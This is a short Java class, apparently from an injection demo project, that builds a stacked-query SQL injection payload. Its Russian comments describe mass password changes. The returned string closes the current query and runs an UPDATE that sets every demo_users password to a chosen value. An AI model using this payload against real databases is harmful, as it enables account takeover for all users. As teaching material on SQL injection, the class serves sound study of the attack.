package io.tennis_scoreboard.demo.payload;

/**
 * Формирует "полезную нагрузку" для массовой смены паролей
 * с использованием техники сложенного запроса (Stacked Query).
 */
public class StackedMassUpdatePayload implements InjectionPayload {

    private final String newPassword;

    public StackedMassUpdatePayload(String newPassword) {
        this.newPassword = newPassword;
    }

    @Override
    public String get() {
        // Завершаем SELECT-запрос и начинаем новый UPDATE
        return "' ; UPDATE demo_users SET demo_password = '" + newPassword + "' -- ";
    }
}
